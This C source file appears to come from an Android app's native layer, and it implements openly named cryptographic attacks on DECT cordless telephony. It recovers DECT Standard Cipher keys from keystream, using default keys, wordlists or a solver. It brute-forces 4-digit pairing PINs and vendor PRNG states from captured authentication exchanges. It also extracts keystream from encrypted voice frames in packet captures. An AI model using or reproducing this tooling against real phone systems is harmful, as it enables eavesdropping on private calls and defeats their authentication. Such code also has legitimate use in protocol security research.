#include <jni.h>
#include <ctype.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

#ifdef _OPENMP
#include <omp.h>
#endif

#include "dsc_cipher.h"
#include "dsc_collector.h"
#include "dsc_solver.h"
#include "dsaa.h"
#include "dsaa_attack.h"

static bool parse_hex_bytes(const char *hex, uint8_t *out, size_t expected_bytes) {
    if (!hex || !out) return false;
    size_t nibbles = 0;
    uint8_t cur = 0;
    for (const char *p = hex; *p; p++) {
        char c = *p;
        if (c == ':' || c == '-' || c == ' ' || c == '\t' || c == '\r' || c == '\n')
            continue;
        int v = -1;
        if (c >= '0' && c <= '9') v = c - '0';
        else if (c >= 'a' && c <= 'f') v = 10 + (c - 'a');
        else if (c >= 'A' && c <= 'F') v = 10 + (c - 'A');
        else return false;

        if (nibbles >= expected_bytes * 2u) return false;
        if ((nibbles & 1u) == 0u) {
            cur = (uint8_t)(v << 4);
        } else {
            out[nibbles / 2u] = (uint8_t)(cur | (uint8_t)v);
        }
        nibbles++;
    }
    return nibbles == expected_bytes * 2u;
}

static void format_hex64(const uint8_t ck[DSC_KEY_BYTES], char out[17]) {
    static const char hex[] = "0123456789ABCDEF";
    for (int i = 0; i < DSC_KEY_BYTES; i++) {
        out[2 * i]     = hex[(ck[i] >> 4) & 0x0Fu];
        out[2 * i + 1] = hex[ck[i] & 0x0Fu];
    }
    out[16] = '\0';
}

static double wall_sec_now(void) {
#ifdef _OPENMP
    return omp_get_wtime();
#else
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec * 1e-9;
#endif
}

JNIEXPORT jstring JNICALL
Java_com_dedective_app_core_NativeCryptoAttack_nativeSolveKs(
        JNIEnv *env, jobject thiz, jstring ksPath) {
    (void)thiz;
    if (!ksPath) return NULL;
    const char *path = (*env)->GetStringUTFChars(env, ksPath, NULL);
    if (!path) return NULL;

    dsc_ks_sample_t *samples = NULL;
    size_t count = dsc_solver_load_samples(path, &samples);
    (*env)->ReleaseStringUTFChars(env, ksPath, path);

    if (count == 0 || !samples) {
        free(samples);
        return NULL;
    }

    uint8_t ck[DSC_KEY_BYTES] = {0};
    const char *preset = NULL;
    bool ok = dsc_solver_try_default_keys(samples, count, ck, &preset);
    if (!ok) {
        ok = dsc_solver_recover_key(samples, count, ck);
    }
    free(samples);

    if (!ok) return NULL;
    char hex[17];
    format_hex64(ck, hex);
    return (*env)->NewStringUTF(env, hex);
}

JNIEXPORT jstring JNICALL
Java_com_dedective_app_core_NativeCryptoAttack_nativeCheckWordlist(
        JNIEnv *env, jobject thiz, jstring ksPath, jstring wordlistPath) {
    (void)thiz;
    if (!ksPath || !wordlistPath) return NULL;
    const char *kpath = (*env)->GetStringUTFChars(env, ksPath, NULL);
    const char *wpath = (*env)->GetStringUTFChars(env, wordlistPath, NULL);
    if (!kpath || !wpath) {
        if (kpath) (*env)->ReleaseStringUTFChars(env, ksPath, kpath);
        if (wpath) (*env)->ReleaseStringUTFChars(env, wordlistPath, wpath);
        return NULL;
    }

    dsc_ks_sample_t *samples = NULL;
    size_t count = dsc_solver_load_samples(kpath, &samples);
    (*env)->ReleaseStringUTFChars(env, ksPath, kpath);

    if (count == 0 || !samples) {
        (*env)->ReleaseStringUTFChars(env, wordlistPath, wpath);
        free(samples);
        return NULL;
    }

    uint8_t ck[DSC_KEY_BYTES] = {0};
    const char *preset = NULL;
    bool found = dsc_solver_try_default_keys(samples, count, ck, &preset);

    if (!found) {
        FILE *wl = fopen(wpath, "r");
        if (wl) {
            char line[256];
            while (fgets(line, sizeof(line), wl)) {
                if (line[0] == '#' || line[0] == '\n' || line[0] == '\r') continue;
                if (parse_hex_bytes(line, ck, DSC_KEY_BYTES)) {
                    if (dsc_solver_verify_key(ck, samples, count)) {
                        found = true;
                        break;
                    }
                }
            }
            fclose(wl);
        }
    }

    (*env)->ReleaseStringUTFChars(env, wordlistPath, wpath);
    free(samples);

    if (!found) return NULL;
    char hex[17];
    format_hex64(ck, hex);
    return (*env)->NewStringUTF(env, hex);
}

JNIEXPORT jstring JNICALL
Java_com_dedective_app_core_NativeCryptoAttack_nativePinSweep(
        JNIEnv *env, jobject thiz,
        jstring rsPairHex, jstring rsAuthHex, jstring randFHex, jstring res1Hex) {
    (void)thiz;
    if (!rsPairHex || !rsAuthHex || !randFHex || !res1Hex) return NULL;

    const char *s_rsp  = (*env)->GetStringUTFChars(env, rsPairHex, NULL);
    const char *s_rsa  = (*env)->GetStringUTFChars(env, rsAuthHex, NULL);
    const char *s_rf   = (*env)->GetStringUTFChars(env, randFHex, NULL);
    const char *s_res1 = (*env)->GetStringUTFChars(env, res1Hex, NULL);

    uint8_t rs_pair[8] = {0};
    dsaa_auth_capture_t auth;
    memset(&auth, 0, sizeof(auth));

    bool valid = s_rsp && s_rsa && s_rf && s_res1 &&
                 parse_hex_bytes(s_rsp, rs_pair, 8) &&
                 parse_hex_bytes(s_rsa, auth.rs, 8) &&
                 parse_hex_bytes(s_rf, auth.rand_f, 8) &&
                 parse_hex_bytes(s_res1, auth.res1, 4);

    if (s_rsp)  (*env)->ReleaseStringUTFChars(env, rsPairHex, s_rsp);
    if (s_rsa)  (*env)->ReleaseStringUTFChars(env, rsAuthHex, s_rsa);
    if (s_rf)   (*env)->ReleaseStringUTFChars(env, randFHex, s_rf);
    if (s_res1) (*env)->ReleaseStringUTFChars(env, res1Hex, s_res1);

    if (!valid) return NULL;

    char pin[5] = {0};
    uint8_t ck[DSC_KEY_BYTES] = {0};
    if (!dsaa_search_4digit_pin(rs_pair, &auth, pin, ck)) {
        return NULL;
    }

    char hex[17];
    format_hex64(ck, hex);
    char out[64];
    snprintf(out, sizeof(out), "PIN:%s|CK:%s", pin, hex);
    return (*env)->NewStringUTF(env, out);
}

JNIEXPORT jstring JNICALL
Java_com_dedective_app_core_NativeCryptoAttack_nativePrngSweep(
        JNIEnv *env, jobject thiz,
        jstring pinOrAc, jstring rsAuthHex, jstring randFHex, jstring res1Hex) {
    (void)thiz;
    if (!pinOrAc || !rsAuthHex || !randFHex || !res1Hex) return NULL;

    const char *s_pin  = (*env)->GetStringUTFChars(env, pinOrAc, NULL);
    const char *s_rsa  = (*env)->GetStringUTFChars(env, rsAuthHex, NULL);
    const char *s_rf   = (*env)->GetStringUTFChars(env, randFHex, NULL);
    const char *s_res1 = (*env)->GetStringUTFChars(env, res1Hex, NULL);

    dsaa_auth_capture_t auth;
    memset(&auth, 0, sizeof(auth));
    size_t pin_len = s_pin ? strlen(s_pin) : 0;

    bool valid = s_pin && pin_len > 0 && s_rsa && s_rf && s_res1 &&
                 parse_hex_bytes(s_rsa, auth.rs, 8) &&
                 parse_hex_bytes(s_rf, auth.rand_f, 8) &&
                 parse_hex_bytes(s_res1, auth.res1, 4);

    uint8_t ck[DSC_KEY_BYTES] = {0};
    uint8_t xv = 0;
    uint16_t cnt = 0;
    bool ok = false;
    if (valid) {
        ok = dsaa_search_vendor_a_prng((const uint8_t *)s_pin, pin_len, &auth, ck, &xv, &cnt);
    }

    if (s_pin)  (*env)->ReleaseStringUTFChars(env, pinOrAc, s_pin);
    if (s_rsa)  (*env)->ReleaseStringUTFChars(env, rsAuthHex, s_rsa);
    if (s_rf)   (*env)->ReleaseStringUTFChars(env, randFHex, s_rf);
    if (s_res1) (*env)->ReleaseStringUTFChars(env, res1Hex, s_res1);

    if (!ok) return NULL;
    char hex[17];
    format_hex64(ck, hex);
    char out[96];
    snprintf(out, sizeof(out), "XOR:%02X|CNT:%04X|CK:%s", xv, cnt, hex);
    return (*env)->NewStringUTF(env, out);
}

JNIEXPORT jstring JNICALL
Java_com_dedective_app_core_NativeCryptoAttack_nativeComboSweep(
        JNIEnv *env, jobject thiz,
        jstring rsAuthHex, jstring randFHex, jstring res1Hex,
        jint pinStart, jint pinEnd) {
    (void)thiz;
    if (!rsAuthHex || !randFHex || !res1Hex) return NULL;

    const char *s_rsa  = (*env)->GetStringUTFChars(env, rsAuthHex, NULL);
    const char *s_rf   = (*env)->GetStringUTFChars(env, randFHex, NULL);
    const char *s_res1 = (*env)->GetStringUTFChars(env, res1Hex, NULL);

    dsaa_auth_capture_t auth;
    memset(&auth, 0, sizeof(auth));
    bool valid = s_rsa && s_rf && s_res1 &&
                 parse_hex_bytes(s_rsa, auth.rs, 8) &&
                 parse_hex_bytes(s_rf, auth.rand_f, 8) &&
                 parse_hex_bytes(s_res1, auth.res1, 4);

    if (s_rsa)  (*env)->ReleaseStringUTFChars(env, rsAuthHex, s_rsa);
    if (s_rf)   (*env)->ReleaseStringUTFChars(env, randFHex, s_rf);
    if (s_res1) (*env)->ReleaseStringUTFChars(env, res1Hex, s_res1);

    if (!valid) return NULL;

    char pin[5] = {0};
    uint8_t xv = 0;
    uint16_t cnt = 0;
    uint8_t ck[DSC_KEY_BYTES] = {0};
    if (!dsaa_search_combo_pin_prng(&auth, (int)pinStart, (int)pinEnd, pin, ck, &xv, &cnt)) {
        return NULL;
    }

    char hex[17];
    format_hex64(ck, hex);
    char out[96];
    snprintf(out, sizeof(out), "PIN:%s|XOR:%02X|CNT:%04X|CK:%s", pin, xv, cnt, hex);
    return (*env)->NewStringUTF(env, out);
}

JNIEXPORT jint JNICALL
Java_com_dedective_app_core_NativeCryptoAttack_nativeExtractSilenceKsFromPcap(
        JNIEnv *env, jobject thiz, jstring pcapPath, jstring outKsPath) {
    (void)thiz;
    if (!pcapPath || !outKsPath) return -1;
    const char *pp = (*env)->GetStringUTFChars(env, pcapPath, NULL);
    const char *kp = (*env)->GetStringUTFChars(env, outKsPath, NULL);
    if (!pp || !kp) {
        if (pp) (*env)->ReleaseStringUTFChars(env, pcapPath, pp);
        if (kp) (*env)->ReleaseStringUTFChars(env, outKsPath, kp);
        return -1;
    }

    FILE *fp = fopen(pp, "rb");
    if (!fp) {
        (*env)->ReleaseStringUTFChars(env, pcapPath, pp);
        (*env)->ReleaseStringUTFChars(env, outKsPath, kp);
        return -2;
    }

    uint8_t ghdr[24];
    if (fread(ghdr, 1, 24, fp) != 24) {
        fclose(fp);
        (*env)->ReleaseStringUTFChars(env, pcapPath, pp);
        (*env)->ReleaseStringUTFChars(env, outKsPath, kp);
        return -3;
    }

    uint32_t magic_le = (uint32_t)ghdr[0] |
                        ((uint32_t)ghdr[1] << 8) |
                        ((uint32_t)ghdr[2] << 16) |
                        ((uint32_t)ghdr[3] << 24);
    bool big_endian = false;
    if (magic_le == 0xD4C3B2A1u) {
        big_endian = true;
    } else if (magic_le != 0xA1B2C3D4u) {
        fclose(fp);
        (*env)->ReleaseStringUTFChars(env, pcapPath, pp);
        (*env)->ReleaseStringUTFChars(env, outKsPath, kp);
        return -3;
    }

    dsc_collector_t col;
    if (!dsc_collector_open(&col, NULL, kp)) {
        fclose(fp);
        (*env)->ReleaseStringUTFChars(env, pcapPath, pp);
        (*env)->ReleaseStringUTFChars(env, outKsPath, kp);
        return -4;
    }

    static const uint16_t rcrc_tbl[16] = {
        0x0000u, 0x0589u, 0x0b12u, 0x0e9bu, 0x1624u, 0x13adu, 0x1d36u, 0x18bfu,
        0x2c48u, 0x29c1u, 0x275au, 0x22d3u, 0x3a6cu, 0x3fe5u, 0x317eu, 0x34f7u
    };

    /* Track MFN, last RFP FN, and MT cipher state independently per duplex TDMA slot pair (0..11)
     * so neighbor base stations or unsynced idle slots on the same carrier never corrupt call MFN. */
    uint32_t mfn_pair[12]        = {0};
    bool     mfn_synced_pair[12] = {false};
    uint8_t  last_rfp_fn[12];
    bool     saw_mt_pair[12]     = {false};
    bool     cipher_on_pair[12]  = {false};
    uint32_t fallback_mfn        = 0;
    bool     fallback_mfn_synced = false;
    memset(last_rfp_fn, 0xFF, sizeof(last_rfp_fn));

    uint8_t  pkt[512];
    uint8_t  rhdr[16];

    while (fread(rhdr, 1, 16, fp) == 16) {
        if (dsc_solver_is_cancelled()) break;
        uint32_t incl_len = big_endian
            ? (((uint32_t)rhdr[8] << 24) | ((uint32_t)rhdr[9] << 16) | ((uint32_t)rhdr[10] << 8) | (uint32_t)rhdr[11])
            : ((uint32_t)rhdr[8] | ((uint32_t)rhdr[9] << 8) | ((uint32_t)rhdr[10] << 16) | ((uint32_t)rhdr[11] << 24));
        if (incl_len > sizeof(pkt)) {
            if (fseek(fp, (long)incl_len, SEEK_CUR) != 0) break;
            continue;
        }
        if (fread(pkt, 1, incl_len, fp) != incl_len) break;
        if (incl_len < 72u || incl_len >= 130u) continue;
        if (pkt[12] != 0x23u || pkt[13] != 0x23u) continue;

        /* Verify A-field RCRC-16 on pkt[24..31] */
        uint16_t rcrc = 0u;
        for (int b = 0; b < 6; b++) {
            uint8_t v = pkt[24 + b];
            unsigned idx = (rcrc >> 12) ^ (v >> 4);
            rcrc = (uint16_t)(rcrc_tbl[idx & 0x0Fu] ^ (uint16_t)(rcrc << 4));
            idx = (rcrc >> 12) ^ (v & 0x0Fu);
            rcrc = (uint16_t)(rcrc_tbl[idx & 0x0Fu] ^ (uint16_t)(rcrc << 4));
        }
        rcrc ^= 0x0001u;
        uint16_t recv_rcrc = ((uint16_t)pkt[30] << 8) | (uint16_t)pkt[31];
        if (rcrc != recv_rcrc) continue;

        uint8_t slot = pkt[16] % 24u;
        uint8_t pair = slot % 12u;
        uint8_t fn = pkt[17] & 0x0Fu;
        bool is_pp = (pkt[22] == 0x16u && pkt[23] == 0x75u);

        if (!is_pp) {
            if (last_rfp_fn[pair] != 0xFFu && fn < last_rfp_fn[pair] && mfn_synced_pair[pair]) {
                mfn_pair[pair] = (mfn_pair[pair] + 1u) & 0xFFFFFFu;
                fallback_mfn = mfn_pair[pair];
            }
            last_rfp_fn[pair] = fn;
        }

        uint8_t ta = (pkt[24] >> 5) & 0x07u;
        if (ta == 4u) {
            /* Qt system info: qh == 6 carries authoritative 24-bit MFN in pkt[27..29] */
            uint8_t qh = (pkt[25] >> 4) & 0x0Fu;
            if (qh == 6u) {
                uint32_t mfn_val = ((uint32_t)pkt[27] << 16) |
                                   ((uint32_t)pkt[28] << 8)  |
                                   (uint32_t)pkt[29];
                mfn_pair[pair] = mfn_val;
                mfn_synced_pair[pair] = true;
                fallback_mfn = mfn_val;
                fallback_mfn_synced = true;
            }
        } else if (ta == 2u) {
            /* MT encryption control (mtHdr == 5) */
            uint8_t mt_hdr = (pkt[25] >> 4) & 0x0Fu;
            uint8_t mt_cmd = pkt[25] & 0x0Fu;
            if (mt_hdr == 5u) {
                saw_mt_pair[pair] = true;
                if (mt_cmd == 0x1u || mt_cmd == 0x9u || mt_cmd == 0x2u || mt_cmd == 0xAu) {
                    cipher_on_pair[pair] = true;
                } else if (mt_cmd == 0x5u || mt_cmd == 0x6u || mt_cmd == 0xBu) {
                    cipher_on_pair[pair] = false;
                }
            }
        }

        bool voice_present = ((pkt[24] >> 1) & 0x07u) == 0u;
        bool has_mfn = mfn_synced_pair[pair] || fallback_mfn_synced;
        if (!has_mfn || !voice_present) continue;
        if (saw_mt_pair[pair] && !cipher_on_pair[pair]) continue;

        uint32_t active_mfn = mfn_synced_pair[pair] ? mfn_pair[pair] : fallback_mfn;
        uint64_t iv = dsc_build_iv_basic(fn, active_mfn);
        dsc_direction_t dir = is_pp ? DSC_DIR_PP_TO_FP : DSC_DIR_FP_TO_PP;
        dsc_collector_try_b_silence(&col, iv, dir, &pkt[32]);
    }

    int extracted = (int)col.ks_count;
    dsc_collector_close(&col);
    fclose(fp);
    (*env)->ReleaseStringUTFChars(env, pcapPath, pp);
    (*env)->ReleaseStringUTFChars(env, outKsPath, kp);
    return extracted;
}

JNIEXPORT void JNICALL
Java_com_dedective_app_core_NativeCryptoAttack_nativeRequestCancel(
        JNIEnv *env, jobject thiz) {
    (void)env;
    (void)thiz;
    dsc_solver_request_cancel();
}

JNIEXPORT void JNICALL
Java_com_dedective_app_core_NativeCryptoAttack_nativeResetCancel(
        JNIEnv *env, jobject thiz) {
    (void)env;
    (void)thiz;
    dsc_solver_reset_cancel();
}

JNIEXPORT jstring JNICALL
Java_com_dedective_app_core_NativeCryptoAttack_nativeBenchmark(
        JNIEnv *env, jobject thiz, jint log2Keys) {
    (void)thiz;
    int bits = (int)log2Keys;
    if (bits < 10) bits = 10;
    if (bits > 28) bits = 28;
    uint64_t nkeys = 1ULL << bits;

    double dsc_dt = 0.0, dsc_kps = 0.0;
    dsc_solver_benchmark(nkeys, &dsc_dt, &dsc_kps);

    dsaa_auth_capture_t auth;
    memset(&auth, 0xA5, sizeof(auth));
    uint8_t rs_pair[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    uint8_t ac[16] = {'1', '2', '3', '4', 0};
    const uint32_t dsaa_iters = 100000u;
    double t0 = wall_sec_now();
    volatile uint32_t hits = 0;
    #pragma omp parallel for reduction(+:hits) schedule(static)
    for (uint32_t i = 0; i < dsaa_iters; i++) {
        uint8_t rs_tmp[8];
        memcpy(rs_tmp, rs_pair, 8);
        rs_tmp[0] ^= (uint8_t)(i & 0xFFu);
        rs_tmp[1] ^= (uint8_t)((i >> 8) & 0xFFu);
        if (dsaa_verify_ac_candidate(ac, 4, rs_tmp, &auth, NULL, NULL)) hits++;
    }
    double dsaa_dt = wall_sec_now() - t0;
    if (dsaa_dt < 1e-6) dsaa_dt = 1e-6;
    double dsaa_rate = (double)dsaa_iters / dsaa_dt;
    (void)hits;

    int threads = 1;
#ifdef _OPENMP
    threads = omp_get_max_threads();
#endif

    char out[256];
    snprintf(out, sizeof(out),
             "Threads: %d | DSC: %.2f Mkeys/s (2^30 ~%.1fs, 2^34 ~%.1fs) | DSAA: %.1f kAuth/s",
             threads,
             dsc_kps / 1e6,
             1073741824.0 / dsc_kps,
             17179869184.0 / dsc_kps,
             dsaa_rate / 1e3);
    return (*env)->NewStringUTF(env, out);
}

JNIEXPORT jboolean JNICALL
Java_com_dedective_app_core_NativeCryptoAttack_nativeAppendSilenceSample(
        JNIEnv *env, jobject thiz,
        jstring outKsPath, jlong iv, jboolean isPp, jbyteArray bCipher) {
    (void)thiz;
    if (!outKsPath || !bCipher) return JNI_FALSE;
    jsize blen = (*env)->GetArrayLength(env, bCipher);
    if (blen < DSC_BFIELD_BYTES) return JNI_FALSE;

    const char *kp = (*env)->GetStringUTFChars(env, outKsPath, NULL);
    if (!kp) return JNI_FALSE;

    jbyte b_raw[DSC_BFIELD_BYTES];
    (*env)->GetByteArrayRegion(env, bCipher, 0, DSC_BFIELD_BYTES, b_raw);

    static const uint8_t scrt[8][31] = {
        {0x3B,0xCD,0x21,0x5D,0x88,0x65,0xBD,0x44,0xEF,0x34,0x85,0x76,0x21,0x96,0xF5,
         0x13,0xBC,0xD2,0x15,0xD8,0x86,0x5B,0xD4,0x4E,0xF3,0x48,0x57,0x62,0x19,0x6F,0x51},
        {0x32,0xDE,0xA2,0x77,0x9A,0x42,0xBB,0x10,0xCB,0x7A,0x89,0xDE,0x69,0x0A,0xEC,
         0x43,0x2D,0xEA,0x27,0x79,0xA4,0x2B,0xB1,0x0C,0xB7,0xA8,0x9D,0xE6,0x90,0xAE,0xC4},
        {0x2D,0xEA,0x27,0x79,0xA4,0x2B,0xB1,0x0C,0xB7,0xA8,0x9D,0xE6,0x90,0xAE,0xC4,
         0x32,0xDE,0xA2,0x77,0x9A,0x42,0xBB,0x10,0xCB,0x7A,0x89,0xDE,0x69,0x0A,0xEC,0x43},
        {0x27,0x79,0xA4,0x2B,0xB1,0x0C,0xB7,0xA8,0x9D,0xE6,0x90,0xAE,0xC4,0x32,0xDE,
         0xA2,0x77,0x9A,0x42,0xBB,0x10,0xCB,0x7A,0x89,0xDE,0x69,0x0A,0xEC,0x43,0x2D,0xEA},
        {0x19,0x6F,0x51,0x3B,0xCD,0x21,0x5D,0x88,0x65,0xBD,0x44,0xEF,0x34,0x85,0x76,
         0x21,0x96,0xF5,0x13,0xBC,0xD2,0x15,0xD8,0x86,0x5B,0xD4,0x4E,0xF3,0x48,0x57,0x62},
        {0x13,0xBC,0xD2,0x15,0xD8,0x86,0x5B,0xD4,0x4E,0xF3,0x48,0x57,0x62,0x19,0x6F,
         0x51,0x3B,0xCD,0x21,0x5D,0x88,0x65,0xBD,0x44,0xEF,0x34,0x85,0x76,0x21,0x96,0xF5},
        {0x0C,0xB7,0xA8,0x9D,0xE6,0x90,0xAE,0xC4,0x32,0xDE,0xA2,0x77,0x9A,0x42,0xBB,
         0x10,0xCB,0x7A,0x89,0xDE,0x69,0x0A,0xEC,0x43,0x2D,0xEA,0x27,0x79,0xA4,0x2B,0xB1},
        {0x79,0xA4,0x2B,0xB1,0x0C,0xB7,0xA8,0x9D,0xE6,0x90,0xAE,0xC4,0x32,0xDE,0xA2,
         0x77,0x9A,0x42,0xBB,0x10,0xCB,0x7A,0x89,0xDE,0x69,0x0A,0xEC,0x43,0x2D,0xEA,0x27},
    };

    dsc_ks_sample_t smp;
    memset(&smp, 0, sizeof(smp));
    smp.iv   = ((uint64_t)iv) & 0x7FFFFFFFFULL;
    smp.dir  = isPp ? (uint8_t)DSC_DIR_PP_TO_FP : (uint8_t)DSC_DIR_FP_TO_PP;
    smp.type = (uint8_t)DSC_SAMPLE_B_SILENCE;
    uint8_t fn_mod = (uint8_t)(smp.iv & 0x07u);
    for (int i = 0; i < DSC_BFIELD_BYTES; i++) {
        uint8_t plain_scr = (uint8_t)(0xFFu ^ scrt[fn_mod][i % 31]);
        smp.keystream[i] = (uint8_t)(((uint8_t)b_raw[i]) ^ plain_scr);
    }

    FILE *fp = fopen(kp, "ab");
    jboolean ok = JNI_FALSE;
    if (fp) {
        if (fwrite(&smp, sizeof(smp), 1, fp) == 1) ok = JNI_TRUE;
        fclose(fp);
    }
    (*env)->ReleaseStringUTFChars(env, outKsPath, kp);
    return ok;
}
